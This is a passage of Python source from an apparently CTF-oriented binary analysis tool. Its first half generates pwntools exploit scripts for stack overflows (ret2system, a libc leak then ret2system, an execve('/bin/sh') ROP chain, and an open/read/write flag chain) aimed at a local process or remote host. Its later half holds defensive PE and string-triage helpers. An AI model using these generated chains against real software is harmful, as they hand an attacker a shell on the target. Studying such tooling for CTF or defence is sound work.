        kv("pop rdi; ret (binary)", hex(pop_rdi_bin) if pop_rdi_bin else "Not found", key_width=26,
           color=C.GREEN if pop_rdi_bin else C.YELLOW)
        if pop_rdi_bin_fallback:
            note("Not in our own byte-scan — found via ROPgadget/ropper fallback instead")
        if pop_rdi_libc_fallback:
            note("libc's pop rdi; ret also came from the ROPgadget/ropper fallback, not our own scan")

    if elf.pie:
        note("PIE is enabled — the addresses below are file-relative. You'll need a separate "
             "leak of the binary's own base before they're valid at runtime (or test with ASLR off)")
    if elf.canary:
        note("Stack canary is enabled — you'll need to leak or otherwise bypass it before "
             "a raw offset overwrite like this will work")

    # ── Auto-offset (DYNAMIC; requires explicit authorization + TTY confirmation
    #    + verified safe environment; --auto-offset alone is insufficient) ──
    offset_value = None
    _dynamic_permitted_now = False
    if args.auto_offset:
        if not _dynamic_permitted_flag:
            print(f"\n  {C.YELLOW}[!] --auto-offset requested but NOT executed: requires explicit "
                  f"authorization via {DYNAMIC_EXECUTION_FLAG}. Static analysis continues.{C.RESET}")
            _record_execution(summary, requested=True, allowed=False, performed=False,
                              status="refused", reason=f"missing {DYNAMIC_EXECUTION_FLAG}",
                              authorized_by=None)
        else:
            _dynamic_permitted_now = False
            _confirm = _confirm_dynamic_tty(f"--auto-offset will EXECUTE {os.path.basename(path)} locally "
                                            f"with a cyclic pattern. Continue?")
            if not _confirm:
                print(f"\n  {C.YELLOW}[!] dynamic execution not confirmed (TTY 'yes' required). "
                      f"Skipping; static analysis continues.{C.RESET}")
                _record_execution(summary, requested=True, allowed=False, performed=False,
                                  status="refused", reason="TTY confirmation not given")
            else:
                print(f"\n  {C.YELLOW}[!] dynamic execution requested; checking environment...{C.RESET}")
                offset_value, msg = find_offset_dynamic(
                    path, elf, timeout=args.auto_offset_timeout, dynamic_authorized=True)
                # `_dynamic_environment_safe(work)` was applied inside find_offset_dynamic;
                # `performed` is True only if we got here without a `refused` result.
                refused = isinstance(msg, str) and msg.startswith("dynamic execution refused")
                _dynamic_permitted_now = not refused and _DYNAMIC_AUTHORIZED is False
                _record_execution(summary, requested=True, allowed=not refused,
                                  performed=not refused,
                                  status="succeeded" if (not refused and offset_value is not None)
                                         else ("refused" if refused else "failed"),
                                  command=[path], cleaned_up=True, reason=msg)
                if offset_value is not None:
                    print(f"  {C.GREEN}[+] Detected OFFSET = {offset_value} ({msg}){C.RESET}")
                else:
                    print(f"  {C.YELLOW}[!] Could not auto-detect an offset: {msg}{C.RESET}")

    if offset_value is not None:
        offset_line = f"OFFSET = {offset_value}              # auto-detected via --auto-offset"
    else:
        offset_line = "OFFSET = <FILL IN>          # bytes to reach the saved return address (use cyclic())"
        if not args.auto_offset:
            note("Add --auto-offset + " + DYNAMIC_EXECUTION_FLAG +
                 " to authorize running the target and detect OFFSET automatically")

    can_verify = _dynamic_permitted_now and offset_value is not None
    if _dynamic_permitted_now and offset_value is not None:
        if elf.pie:
            note("Skipping local auto-verify: PIE is enabled (needs an extra base leak this tool "
                 "doesn't automate)")
            can_verify = False
        elif bits != 64:
            note("Skipping local auto-verify: only implemented for x86-64 targets right now")
            can_verify = False

    # ── Strategy selection ──
    strategy = None
    if have_system and binsh_addr:
        strategy = "A"
    elif have_puts or have_printf:
        strategy = "B"

    # Resolve syscall-arg gadgets once (independent of what we'll use them for).
    # Prefer a single combined "pop rdi; pop rsi; pop rdx; ret" gadget when the
    # binary has one (shorter chain); fall back to three separate 2-instruction
    # gadgets otherwise.
    syscall_gadgets = {}
    syscall_mode = None
    syscall_gadgets_from_fallback = False
    combo3, fb1 = _first_gadget_with_fallback(bin_gadgets, "pop rdi; pop rsi; pop rdx; ret", path)
    pop_rax_g, fb2 = _first_gadget_with_fallback(bin_gadgets, "pop rax; ret", path)
    syscall_g, fb3 = _first_gadget_with_fallback(bin_gadgets, "syscall", path)
    if bits == 64 and pop_rax_g and syscall_g:
        if combo3:
            syscall_gadgets = {"pop rax; ret": pop_rax_g, "combo3": combo3, "syscall": syscall_g}
            syscall_mode = "combined"
            syscall_gadgets_from_fallback = fb1 or fb2 or fb3
        else:
            rdi_g, fb4 = _first_gadget_with_fallback(bin_gadgets, "pop rdi; ret", path)
            rsi_g, fb5 = _first_gadget_with_fallback(bin_gadgets, "pop rsi; ret", path)
            rdx_g, fb6 = _first_gadget_with_fallback(bin_gadgets, "pop rdx; ret", path)
            if rdi_g and rsi_g and rdx_g:
                syscall_gadgets = {
                    "pop rax; ret": pop_rax_g, "pop rdi; ret": rdi_g,
                    "pop rsi; ret": rsi_g, "pop rdx; ret": rdx_g,
                    "syscall": syscall_g,
                }
                syscall_mode = "individual"
                syscall_gadgets_from_fallback = any((fb2, fb3, fb4, fb5, fb6))

    # Strategy C: raw execve("/bin/sh") — needs the syscall gadgets above plus
    # a "/bin/sh"-style string already sitting in the binary. execve() never
    # returns on success, so a bare "syscall" (no trailing ret) is fine here.
    strategy_c_ready = bool(binsh_addr and syscall_mode)

    # Strategy D: open("<flag>") -> read(3, buf, N) -> write(1, buf, N) — a
    # CTF-style "just cat the flag" chain. Unlike execve(), each of these
    # syscalls DOES return and needs to hand control back to the next gadget,
    # so this specifically requires a "syscall; ret" gadget (not just a bare
    # "syscall") — otherwise there's nowhere controlled to return to between
    # the three calls. Also needs a flag-like filename and a writable .bss
    # buffer to read into.
    flag_addr, flag_name = (None, None)
    bss_addr = None
    syscall_ret_g, fb7 = _first_gadget_with_fallback(bin_gadgets, "syscall; ret", path)
    syscall_gadgets_from_fallback = syscall_gadgets_from_fallback or fb7
    strategy_d_ready = False
    if syscall_mode and syscall_ret_g:
        flag_addr, flag_name = find_flag_filename(path, elf)
        if flag_addr:
            try:
                bss = elf.get_section_by_name(".bss")
                if bss is not None:
                    bss_addr = bss.header.sh_addr
            except Exception:
                bss_addr = None
        strategy_d_ready = bool(flag_addr and bss_addr)

    if summary is not None:
        if strategy:
            summary["exploit_strategy"] = strategy
        elif strategy_c_ready:
            summary["exploit_strategy"] = "C"
        elif strategy_d_ready:
            summary["exploit_strategy"] = "D"
        else:
            summary["exploit_strategy"] = None

    if strategy is None and not strategy_c_ready and not strategy_d_ready:
        print(f"\n  {C.YELLOW}No clear ret2system/ret2libc/execve path found — this binary may "
              f"need a different technique{C.RESET}")
        _DYNAMIC_AUTHORIZED = prev_authorized
        return

    leak_func = "puts" if have_puts else "printf"
    main_addr = symbols.get("main", elf.entry)
    exit_addr = plt.get("exit", 0xdeadbeef)

    if strategy:
        print(f"\n  {C.BOLD}{C.GREEN}Strategy {strategy}: "
              f"{'Direct ret2system (no leak needed)' if strategy == 'A' else 'Leak libc base, then ret2system'}"
              f"{C.RESET}\n")

        verify_ok, verify_msg, align_used = None, None, False

        if strategy == "A":
            if bits == 64:
                if can_verify:
                    verify_ok, verify_msg, align_used = verify_with_alignment_retry(
                        verify_strategy_a, elf, offset_value, binsh_addr, plt["system"],
                        pop_rdi_bin, libc, pop_rdi_libc_offset, ret_gadget=ret_gadget)

                pop_rdi_line = (f"POP_RDI = {hex(pop_rdi_bin)}          # pop rdi; ret (found in the binary)"
                                 if pop_rdi_bin else
                                 f"POP_RDI = <FILL IN>         # e.g.: ROPgadget --binary {path} --only 'pop|ret' | grep rdi")

                align_line = ""
                align_payload_line = ""
                if align_used and ret_gadget is not None:
                    align_line = (f"ALIGN_RET = {hex(ret_gadget)}      # extra ret — fixes x86-64 stack "
                                   f"alignment for glibc's internal movaps\n")
                    align_payload_line = "payload += p64(ALIGN_RET)          # stack-alignment fixup\n"

                script = f"""from pwn import *

elf = ELF({path!r})
p = process(elf.path)  # or: p = remote('HOST', PORT)

{offset_line}
{pop_rdi_line}
{align_line}payload  = b'A' * OFFSET
payload += p64(POP_RDI)
payload += p64({hex(binsh_addr)})   # "/bin/sh" found inside the binary
{align_payload_line}payload += p64({hex(plt['system'])})   # system@plt

p.sendline(payload)
p.interactive()
"""
            else:
                script = f"""from pwn import *

elf = ELF({path!r})
p = process(elf.path)  # or: p = remote('HOST', PORT)

{offset_line}

payload  = b'A' * OFFSET
payload += p32({hex(plt['system'])})   # system@plt
payload += p32({hex(exit_addr)})       # fake return addr for after system() (exit@plt)
payload += p32({hex(binsh_addr)})      # "/bin/sh" found inside the binary

p.sendline(payload)
p.interactive()
"""
        else:  # strategy B
            libc_line = f"libc = ELF({libc.path!r})  # resolved from this system — verify it matches the TARGET's libc" \
                if libc else \
                "libc = ELF('./libc.so.6')  # <-- put the TARGET's matching libc here (see libc.rip / libc-database)"

            if bits == 64:
                if can_verify:
                    verify_ok, verify_msg, align_used = verify_with_alignment_retry(
                        verify_strategy_b, elf, offset_value, leak_func, main_addr,
                        pop_rdi_bin, libc, pop_rdi_libc_offset, ret_gadget=ret_gadget)

                pop_rdi_line = (f"POP_RDI = {hex(pop_rdi_bin)}          # pop rdi; ret (found in the binary, "
                                 f"safe to use pre-leak)"
                                 if pop_rdi_bin else
                                 f"POP_RDI = <FILL IN>         # e.g.: ROPgadget --binary {path} --only 'pop|ret' | grep rdi")
                pop_rdi_libc_line = (f"POP_RDI_LIBC_OFFSET = {hex(pop_rdi_libc_offset)}   "
                                      f"# pop rdi; ret, offset within libc"
                                      if pop_rdi_libc_offset else
                                      "POP_RDI_LIBC_OFFSET = <FILL IN>   # find with: ROPgadget --binary "
                                      "<libc.so.6> --only 'pop|ret' | grep rdi")

                align_line = ""
                align_payload_line = ""
                if align_used and ret_gadget is not None:
                    align_line = (f"ALIGN_RET = {hex(ret_gadget)}      # extra ret — fixes x86-64 stack "
                                   f"alignment for glibc's internal movaps\n")
                    align_payload_line = "payload2 += p64(ALIGN_RET)          # stack-alignment fixup\n"

                script = f"""from pwn import *

elf  = ELF({path!r})
{libc_line}
p = process(elf.path)  # or: p = remote('HOST', PORT)

{offset_line}
{pop_rdi_line}
{pop_rdi_libc_line}
{align_line}
# Stage 1: leak {leak_func}() to recover the libc base
payload1  = b'A' * OFFSET
payload1 += p64(POP_RDI)
payload1 += p64(elf.got['{leak_func}'])
payload1 += p64(elf.plt['{leak_func}'])
payload1 += p64({hex(main_addr)})   # return to main to send stage 2

p.sendline(payload1)
leaked = u64(p.recvline().strip().ljust(8, b'\\x00'))
libc.address = leaked - libc.symbols['{leak_func}']
log.info(f"libc base: {{hex(libc.address)}}")

# Stage 2: ret2system now that the libc base is known
payload2  = b'A' * OFFSET
payload2 += p64(libc.address + POP_RDI_LIBC_OFFSET)
payload2 += p64(next(libc.search(b'/bin/sh')))
{align_payload_line}payload2 += p64(libc.symbols['system'])

p.sendline(payload2)
p.interactive()
"""
            else:
                script = f"""from pwn import *

elf  = ELF({path!r})
{libc_line}
p = process(elf.path)  # or: p = remote('HOST', PORT)

{offset_line}

# Stage 1: leak {leak_func}() to recover the libc base
payload1  = b'A' * OFFSET
payload1 += p32(elf.plt['{leak_func}'])
payload1 += p32({hex(main_addr)})          # return to main to send stage 2
payload1 += p32(elf.got['{leak_func}'])    # argument to {leak_func}()

p.sendline(payload1)
leaked = u32(p.recvline().strip().ljust(4, b'\\x00'))
libc.address = leaked - libc.symbols['{leak_func}']
log.info(f"libc base: {{hex(libc.address)}}")

# Stage 2: ret2system now that the libc base is known
payload2  = b'A' * OFFSET
payload2 += p32(libc.symbols['system'])
payload2 += p32(0xdeadbeef)                # fake return addr, rarely matters
payload2 += p32(next(libc.search(b'/bin/sh')))

p.sendline(payload2)
p.interactive()
"""

        for line in script.strip("\n").split("\n"):
            print(f"  {C.GRAY}{line}{C.RESET}")

        if bits == 64 and pop_rdi_bin is None:
            note("No `pop rdi; ret` found in the binary's own .text — run with --section gadgets "
                 "to search more broadly (including libc)")

        if can_verify and verify_ok is not None:
            print_verification_result(verify_ok, verify_msg)

    # ── Strategy C: raw execve syscall chain (no libc/system needed at all) ──
    if strategy_c_ready:
        label = " (bonus alternative)" if strategy else ""
        print(f"\n  {C.BOLD}{C.GREEN}Strategy C{label}: raw execve(\"/bin/sh\") syscall chain "
              f"— no libc/system() needed{C.RESET}\n")
        if syscall_gadgets_from_fallback:
            note("One or more of these gadgets weren't in our own byte-scan — filled in via "
                 "a ROPgadget/ropper fallback pass instead")

        if syscall_mode == "combined":
            script_c = f"""from pwn import *

elf = ELF({path!r})
p = process(elf.path)  # or: p = remote('HOST', PORT)

{offset_line}
POP_RAX = {hex(syscall_gadgets['pop rax; ret'])}
POP_RDI_RSI_RDX = {hex(syscall_gadgets['combo3'])}   # pop rdi; pop rsi; pop rdx; ret — one gadget, shorter chain
SYSCALL = {hex(syscall_gadgets['syscall'])}

payload  = b'A' * OFFSET
payload += p64(POP_RAX) + p64(59)              # execve syscall number
payload += p64(POP_RDI_RSI_RDX)
payload += p64({hex(binsh_addr)})              # rdi = "/bin/sh"
payload += p64(0)                              # rsi = argv = NULL
payload += p64(0)                              # rdx = envp = NULL
payload += p64(SYSCALL)

p.sendline(payload)
p.interactive()
"""
        else:
            script_c = f"""from pwn import *

elf = ELF({path!r})
p = process(elf.path)  # or: p = remote('HOST', PORT)

{offset_line}
POP_RAX = {hex(syscall_gadgets['pop rax; ret'])}
POP_RDI = {hex(syscall_gadgets['pop rdi; ret'])}
POP_RSI = {hex(syscall_gadgets['pop rsi; ret'])}
POP_RDX = {hex(syscall_gadgets['pop rdx; ret'])}
SYSCALL = {hex(syscall_gadgets['syscall'])}

payload  = b'A' * OFFSET
payload += p64(POP_RAX) + p64(59)              # execve syscall number
payload += p64(POP_RDI) + p64({hex(binsh_addr)})   # "/bin/sh"
payload += p64(POP_RSI) + p64(0)               # argv = NULL
payload += p64(POP_RDX) + p64(0)               # envp = NULL
payload += p64(SYSCALL)

p.sendline(payload)
p.interactive()
"""
        for line in script_c.strip("\n").split("\n"):
            print(f"  {C.GRAY}{line}{C.RESET}")
        note("This chain uses only gadgets found inside the binary itself — works even "
             "without libc, and is unaffected by which libc version is on the target")

        if can_verify:
            ok, msg = verify_strategy_c(elf, offset_value, binsh_addr, syscall_gadgets, mode=syscall_mode)
            print_verification_result(ok, msg)
    elif bits == 64 and binsh_addr and not strategy:
        missing = [n for n in ["pop rax; ret", "pop rdi; ret", "pop rsi; ret", "pop rdx; ret", "syscall"]
                   if n not in bin_gadgets]
        note(f"A raw execve() syscall chain would also work here, but these gadgets are "
             f"missing from the binary: {', '.join(missing)}")

    # ── Strategy D: open()+read()+write() flag-reading chain ──
    if strategy_d_ready:
        label = " (bonus alternative)" if (strategy or strategy_c_ready) else ""
        print(f"\n  {C.BOLD}{C.GREEN}Strategy D{label}: open+read+write \"{flag_name}\" — "
              f"no libc/system() and no shell needed{C.RESET}\n")

        if syscall_mode == "combined":
            gadget_lines = f"POP_RAX = {hex(syscall_gadgets['pop rax; ret'])}\n" \
                            f"POP_RDI_RSI_RDX = {hex(syscall_gadgets['combo3'])}"
            def _block(rax_val, a1, a2, a3, comment):
                return (f"payload += p64(POP_RAX) + p64({rax_val})              # {comment}\n"
                        f"payload += p64(POP_RDI_RSI_RDX) + p64({a1}) + p64({a2}) + p64({a3})\n"
                        f"payload += p64(SYSCALL)")
        else:
            gadget_lines = f"POP_RAX = {hex(syscall_gadgets['pop rax; ret'])}\n" \
                            f"POP_RDI = {hex(syscall_gadgets['pop rdi; ret'])}\n" \
                            f"POP_RSI = {hex(syscall_gadgets['pop rsi; ret'])}\n" \
                            f"POP_RDX = {hex(syscall_gadgets['pop rdx; ret'])}"
            def _block(rax_val, a1, a2, a3, comment):
                return (f"payload += p64(POP_RAX) + p64({rax_val})              # {comment}\n"
                        f"payload += p64(POP_RDI) + p64({a1})\n"
                        f"payload += p64(POP_RSI) + p64({a2})\n"
                        f"payload += p64(POP_RDX) + p64({a3})\n"
                        f"payload += p64(SYSCALL)")

        open_block = _block(2, hex(flag_addr), 0, 0, "open(flag, O_RDONLY)")
        read_block = _block(0, 3, hex(bss_addr), 0x200, "read(3, buf, 0x200) — assumes flag opened as fd 3")
        write_block = _block(1, 1, hex(bss_addr), 0x200, "write(1, buf, 0x200)")

        script_d = f"""from pwn import *

elf = ELF({path!r})
p = process(elf.path)  # or: p = remote('HOST', PORT)

{offset_line}
{gadget_lines}
SYSCALL = {hex(syscall_ret_g)}   # syscall; ret — needs the ret so we can chain 3 syscalls

payload  = b'A' * OFFSET
{open_block}
{read_block}
{write_block}

p.sendline(payload)
print(p.recvall(timeout=3))
"""
        for line in script_d.strip("\n").split("\n"):
            print(f"  {C.GRAY}{line}{C.RESET}")
        note(f"Found the string {flag_name!r} in the binary and a writable .bss buffer at "
             f"{hex(bss_addr)} to read into")
        note("Assumes the target file gets file descriptor 3 (the next free one after "
             "stdin/stdout/stderr) — true unless the program already opened something else first")
        note(f"The filename is relative — run this from the same directory as the binary "
             f"(or wherever {flag_name!r} actually lives on the target)")

        if can_verify:
            ok, msg = verify_strategy_d(elf, offset_value, flag_addr, bss_addr, syscall_ret_g,
                                         syscall_gadgets, mode=syscall_mode)
            print_verification_result(ok, msg)
    elif bits == 64 and not strategy and not strategy_c_ready:
        flag_probe, flag_probe_name = find_flag_filename(path, elf)
        if flag_probe:
            note(f"Found a possible flag filename ({flag_probe_name!r}) but couldn't build an "
                 f"open/read/write chain — missing syscall-arg gadgets and/or a writable .bss section")




    _DYNAMIC_AUTHORIZED = prev_authorized


def find_interesting_strings(rows):
    # Repetitive/structured text (e.g. "aaaaaaaa...", "00000000...") can still
    # match the blob-length regexes below without actually being a real
    # hash/key/encoded-payload — gate those two specifically on entropy so
    # only genuinely random-looking data gets flagged.
    blob_min_entropy = {"HEX_BLOB": 2.5, "BASE64_BLOB": 3.5}

    matches = []
    for offset, text in rows:
        for tag, pattern in INTERESTING_PATTERNS:
            m = pattern.search(text)
            if not m:
                continue
            if tag in blob_min_entropy:
                if shannon_entropy(m.group().encode()) < blob_min_entropy[tag]:
                    continue  # too repetitive to be real random data — try other patterns
            matches.append((tag, offset, text))
            break
    return matches


def show_interesting_strings(rows, args, summary=None):
    banner("INTERESTING STRINGS")
    matches = find_interesting_strings(rows)

    if summary is not None:
        summary["interesting_count"] = len(matches)

    if not matches:
        print(f"  {C.YELLOW}No URLs, IPs, paths, credential-like strings, or format-string "
              f"patterns found{C.RESET}")
        return

    total = len(matches)
    shown = matches if args.all else matches[:args.limit]
    tag_color = {
        "PRIVATE_KEY": C.RED, "AWS_KEY": C.RED, "CREDENTIAL": C.RED, "SHELL_CMD": C.RED,
        "CRYPTO_WALLET": C.RED,
        "JWT": C.YELLOW, "SQL_QUERY": C.YELLOW, "FORMAT_STR": C.YELLOW,
        "REGISTRY_KEY": C.YELLOW, "IP_PORT": C.YELLOW, "IP": C.YELLOW,
        "URL": C.CYAN, "EMAIL": C.CYAN, "GUID": C.CYAN, "USER_AGENT": C.CYAN,
        "WIN_PATH": C.MAGENTA, "UNIX_PATH": C.MAGENTA,
        "BASE64_BLOB": C.GRAY, "HEX_BLOB": C.GRAY,
    }
    print(f"  {C.BOLD}{'Tag':<14}{'Offset':<12}{'String'}{C.RESET}")
    print(f"  {C.GRAY}{'-' * 60}{C.RESET}")
    for tag, offset, text in shown:
        display = text if len(text) <= 90 else text[:87] + "..."
        color = tag_color.get(tag, C.RESET)
        print(f"  {color}{tag:<14}{C.RESET}0x{offset:08x}   {C.BOLD}{display}{C.RESET}")
    if not args.all and total > args.limit:
        remaining_note(total - args.limit, args.limit)
    note("Categories: PRIVATE_KEY, AWS_KEY, JWT, CRYPTO_WALLET, CREDENTIAL, SHELL_CMD, SQL_QUERY, "
         "FORMAT_STR, REGISTRY_KEY, GUID, USER_AGENT, URL, EMAIL, IP_PORT, IP, WIN_PATH, UNIX_PATH, "
         "BASE64_BLOB, HEX_BLOB")


def show_build_info_elf(path, elf):
    banner("BUILD INFO")
    comment = None
    try:
        sec = elf.get_section_by_name(".comment")
        if sec is not None:
            comment = sec.data().decode(errors="ignore").replace("\x00", " | ").strip(" |")
    except Exception:
        pass
    if comment:
        kv("Compiler", comment)
    else:
        kv("Compiler", "Unknown (no .comment section)", C.YELLOW)
        note("Likely stripped, or built with a toolchain that doesn't emit this section")

    build_id = None
    try:
        out = subprocess.run(["file", path], capture_output=True, text=True).stdout
        m = re.search(r"BuildID\[\w+\]=([0-9a-fA-F]+)", out)
        if m:
            build_id = m.group(1)
    except Exception:
        pass
    kv("Build ID", build_id if build_id else "Not present", C.CYAN if build_id else C.YELLOW)


def show_build_info_pe(pe):
    banner("BUILD INFO")
    ts = pe.FILE_HEADER.TimeDateStamp
    try:
        dt = datetime.fromtimestamp(ts, tz=timezone.utc)
        kv("Compile Timestamp", f"{dt.strftime('%Y-%m-%d %H:%M:%S')} UTC (raw 0x{ts:x})", C.CYAN)
        note("A timestamp far in the past/future can mean it was deliberately altered to mislead analysts")
    except (OverflowError, OSError, ValueError):
        kv("Compile Timestamp", f"raw 0x{ts:x} (out of range, likely zeroed/faked)", C.YELLOW)

    kv("Linker Version", f"{pe.OPTIONAL_HEADER.MajorLinkerVersion}.{pe.OPTIONAL_HEADER.MinorLinkerVersion}")

    pdb_path = None
    if hasattr(pe, "DIRECTORY_ENTRY_DEBUG"):
        for dbg in pe.DIRECTORY_ENTRY_DEBUG:
            entry = getattr(dbg, "entry", None)
            name = getattr(entry, "PdbFileName", None) if entry else None
            if name:
                pdb_path = name.decode(errors="ignore").rstrip("\x00")
                break
    if pdb_path:
        kv("PDB Path", pdb_path, C.CYAN)
        note("Leaks the original build machine's path/username — useful for attribution")
    else:
        kv("PDB Path", "Not present / stripped")


def pe_is_dotnet(pe, diec_result=None, path=None):
    """CLR/.NET check with three independent fallbacks, since a protector
    (e.g. Confuser) can tamper with the optional header in ways that make
    pefile fail to auto-populate DIRECTORY_ENTRY_COM_DESCRIPTOR even though
    the file genuinely is a .NET assembly:
      1. pefile's normal parsed attribute (works for untampered files)
      2. the raw COM-descriptor data-directory entry (index 14) checked by
         hand — survives a shrunk NumberOfRvaAndSizes or other quirks that
         stop pefile from building the attribute
      3. diec's opinion, if it ran
      4. `file`/libmagic's opinion (path given) — this is what caught it
         when the other three missed a Confuser-protected sample: `file`
         reported '... Mono/.Net assembly' straight from its own signature
         database, independent of anything pefile parses
    """
    if hasattr(pe, "DIRECTORY_ENTRY_COM_DESCRIPTOR"):
        return True
    try:
        dd = pe.OPTIONAL_HEADER.DATA_DIRECTORY
        if len(dd) > 14 and dd[14].VirtualAddress and dd[14].Size:
            return True
    except Exception:
        pass
    if diec_is_dotnet(diec_result):
        return True
    if path:
        try:
            out = subprocess.run(["file", path], capture_output=True, text=True, timeout=5).stdout
            if re.search(r"mono|\.net", out, re.IGNORECASE):
                return True
        except Exception:
            pass
    return False


def pe_entry_point_bytes(pe, n=32):
    try:
        rva = pe.OPTIONAL_HEADER.AddressOfEntryPoint
        return pe.get_data(rva, n)
    except Exception:
        return None


def match_entry_point_signature(data):
    if not data:
        return None
    for name, pattern in ENTRY_POINT_SIGNATURES:
        if pattern.match(data):
            return name
    return None


def pe_section_perms(sec):
    r = bool(sec.IMAGE_SCN_MEM_READ)
    w = bool(sec.IMAGE_SCN_MEM_WRITE)
    x = bool(sec.IMAGE_SCN_MEM_EXECUTE)
    return r, w, x


def pe_overlay_info(path, pe):
    """Bytes appended after the last section AND after any Authenticode
    certificate table / COFF symbol table — i.e. data the PE format doesn't
    account for at all. A large unexplained overlay is a classic
    self-extracting-dropper / trojanized-installer technique. Legitimate
    non-stripped MinGW/MSVC debug builds routinely carry a COFF symbol
    table appended after the last section — that's excluded here so it
    isn't mistaken for a dropper payload. Returns (overlay_size, cert_present)."""
    try:
        file_size = os.path.getsize(path)
        end_of_sections = max((s.PointerToRawData + s.SizeOfRawData) for s in pe.sections)
        sec_dir = pe.OPTIONAL_HEADER.DATA_DIRECTORY[4]  # IMAGE_DIRECTORY_ENTRY_SECURITY
        cert_present = bool(sec_dir.VirtualAddress and sec_dir.Size)
        # For this one directory entry, VirtualAddress is actually a raw
        # file offset (PE spec special-case), not an RVA.
        end_of_known = max(end_of_sections, sec_dir.VirtualAddress + sec_dir.Size) if cert_present else end_of_sections

        sym_ptr = pe.FILE_HEADER.PointerToSymbolTable
        num_syms = pe.FILE_HEADER.NumberOfSymbols
        if sym_ptr and num_syms:
            # 18-byte fixed-size symbol records, followed by a 4-byte string
            # table length field (itself included in that length).
            sym_table_end = sym_ptr + num_syms * 18
            try:
                str_table_len = int.from_bytes(open(path, "rb").read()[sym_table_end:sym_table_end + 4] or b"\x00\x00\x00\x00", "little")
            except Exception:
                str_table_len = 0
            end_of_known = max(end_of_known, sym_table_end + max(str_table_len, 4))

        overlay = max(0, file_size - end_of_known)
        return overlay, cert_present
    except Exception:
        return 0, False


def pe_tls_callback_count(pe):
    """Number of TLS callbacks registered (0 if no TLS directory). Executing
    before the real entry point, these are a common anti-debug/anti-analysis
    spot for packers and protectors — currently invisible to this tool."""
    if not hasattr(pe, "DIRECTORY_ENTRY_TLS"):
        return 0
    try:
        tls = pe.DIRECTORY_ENTRY_TLS.struct
        cb_va = tls.AddressOfCallBacks
        if not cb_va:
            return 0
        is_64 = pe.OPTIONAL_HEADER.Magic == 0x20B
        ptr_size = 8 if is_64 else 4
        base = pe.OPTIONAL_HEADER.ImageBase
        rva = cb_va - base
        count = 0
        for i in range(64):  # sane upper bound, real lists are tiny
            raw = pe.get_data(rva + i * ptr_size, ptr_size)
            val = int.from_bytes(raw, "little")
            if val == 0:
                break
            count += 1
        return count
    except Exception:
        return 0


def pe_resource_scan(pe):
    """Walk the resource tree (Type -> Name -> Language -> leaf data) and
    flag entries whose entropy is high AND whose type isn't one where high
    entropy is normal (icons/bitmaps/cursors are already-compressed image
    data — flagging those as 'packed' is a common false positive). Also
    reports whether a VERSION resource exists at all, since legitimate
    signed software usually carries one and malware/packed samples often
    don't."""
    suspicious = []
    has_version = False
    if not hasattr(pe, "DIRECTORY_ENTRY_RESOURCE"):
        return suspicious, has_version

    try:
        for res_type in pe.DIRECTORY_ENTRY_RESOURCE.entries:
            type_id = res_type.struct.Id if res_type.name is None else None
            type_name = RESOURCE_TYPE_NAMES.get(type_id, str(res_type.name) if res_type.name else f"ID_{type_id}")
            if type_id == 16:
                has_version = True
            if not hasattr(res_type, "directory"):
                continue
            for res_name in res_type.directory.entries:
                if not hasattr(res_name, "directory"):
                    continue
                for res_lang in res_name.directory.entries:
                    data_entry = getattr(res_lang, "data", None)
                    if not data_entry:
                        continue
                    try:
                        raw = pe.get_data(data_entry.struct.OffsetToData, data_entry.struct.Size)
                    except Exception:
                        continue
                    if not raw:
                        continue
                    ent = shannon_entropy(raw)
                    if ent >= 7.5 and type_id not in RESOURCE_TYPES_HIGH_ENTROPY_NORMAL:
                        suspicious.append((type_name, ent, len(raw)))
    except Exception:
        pass
    return suspicious, has_version


def resolve_symbol(addr, funcs):
    """Find which function (if any) contains addr, and the offset into it — GDB style."""
    if not funcs:
        return None, None
    for name, f in funcs.items():
        size = f.size if f.size else 1
        if f.address <= addr < f.address + size:
            return name, addr - f.address
    return None, None


def addr_line(addr, name, color=C.CYAN, bits=64, funcs=None):
    width = 8 if bits == 32 else 16
    addr_str = f"0x{addr:0{width}x}"

    fname, offset = resolve_symbol(addr, funcs)
    if fname:
        addr_str += f" <{fname}+0x{offset:x}>"

    styled = f"{C.BOLD}{color}{addr_str}{C.RESET}"
    col_width = 34  # fixed visual column so annotated/plain addresses both align reasonably
    plain_len = len(addr_str)
    fill = " " * max(1, col_width - plain_len)
    print(f"  {styled}{fill}{C.BOLD}{name}{C.RESET}")


def detect_filetype(path):
    with open(path, "rb") as f:
        magic = f.read(4)
    if magic[:4] == b"\x7fELF":
        return "ELF"
    if magic[:2] == b"MZ":
        return "PE"
    return "UNKNOWN"


def get_file_info(path):
    banner("FILE INFO")
    try:
        out = subprocess.run(["file", path], capture_output=True, text=True).stdout.strip()
        info = out.split(":", 1)[1].strip() if ":" in out else out
        kv("Type", info)
    except FileNotFoundError:
        kv("Type", "[!] 'file' utility not found on this system", C.RED)

    size = os.path.getsize(path)
    kv("Size", f"{size:,} bytes ({size / 1024:.1f} KB)")
    kv("Path", str(Path(path).resolve()))


def extract_strings(path, min_len=4):
    """Pure-python equivalent of `strings <file>`: yields (offset, text) for
    runs of printable ASCII bytes at least min_len long. Uses a single regex
    pass over the whole buffer instead of a byte-by-byte Python loop."""
    with open(path, "rb") as f:
        data = f.read()

    pattern = re.compile(rb"[\x20-\x7e\t]{%d,}" % max(1, min_len))
    return [(m.start(), m.group().decode("ascii", errors="ignore")) for m in pattern.finditer(data)]


FLAG_FILENAME_PATTERN = re.compile(r"(?i)\bflag[\w./-]{0,20}\b")


def find_flag_filename(path, elf, min_len=3):
    """Look for a CTF-style 'flag' filename string in the binary and resolve
    its real virtual address (not just the raw file offset)."""
    try:
        rows = extract_strings(path, min_len=min_len)
    except Exception:
        return None, None
    candidates = sorted(
        (text for _, text in rows if len(text) <= 40 and FLAG_FILENAME_PATTERN.search(text)),
        key=len,
    )
    for text in candidates:
        for needle in (text.encode() + b"\x00", text.encode()):
            try:
                addr = next(elf.search(needle))
                return addr, text
            except StopIteration:
                continue
    return None, None


def show_strings(rows, args):
    banner("STRINGS")
    if not rows:
        print(f"  {C.YELLOW}No printable strings found (min length {args.min_len}){C.RESET}")
        return

    total = len(rows)
    shown = rows if args.all else rows[:args.limit]
    print(f"  {C.BOLD}{'Offset':<14}{'String'}{C.RESET}")
    print(f"  {C.GRAY}{'-' * 60}{C.RESET}")
    for offset, text in shown:
        display = text if len(text) <= 100 else text[:97] + "..."
        print(f"  {C.BOLD}{C.CYAN}0x{offset:08x}{C.RESET}    {C.BOLD}{display}{C.RESET}")
    if not args.all and total > args.limit:
        remaining_note(total - args.limit, args.limit)
    note(f"min length: {args.min_len} (use --min-len N to change)")


# ───────────────────────────── ELF ─────────────────────────────

def analyze_elf(path, sections, args, summary):
